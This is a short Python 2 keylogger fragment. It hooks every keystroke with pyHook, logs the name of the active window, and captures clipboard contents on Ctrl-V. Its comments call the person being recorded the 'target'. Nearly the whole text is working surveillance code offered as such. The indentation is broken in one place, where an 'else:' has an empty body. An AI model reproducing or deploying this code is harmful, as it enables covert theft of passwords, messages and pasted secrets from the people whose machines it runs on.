def KeyStroke(event):
  global current_window
  # check to see if target changed windows
  if event.WindowName != current_window:
    current_window = event.WindowName
    get_current_process()
  # if they pressed a standard key
  if event.Ascii > 32 and event.Ascii < 127:
    print chr(event.Ascii),
  else:
  # if [Ctrl-V], get the value on the clipboard
  if event.Key == "V":
    win32clipboard.OpenClipboard()
    pasted_value = win32clipboard.GetClipboardData()
    win32clipboard.CloseClipboard()
    print "[PASTE] - %s" % (pasted_value),
  else:
    print "[%s]" % event.Key,
  # pass execution to next hook registered
  return True
  
# create and register a hook manager
kl = pyHook.HookManager()
kl.KeyDown = KeyStroke
# register the hook and execute forever
kl.HookKeyboard()
pythoncom.PumpMessages()
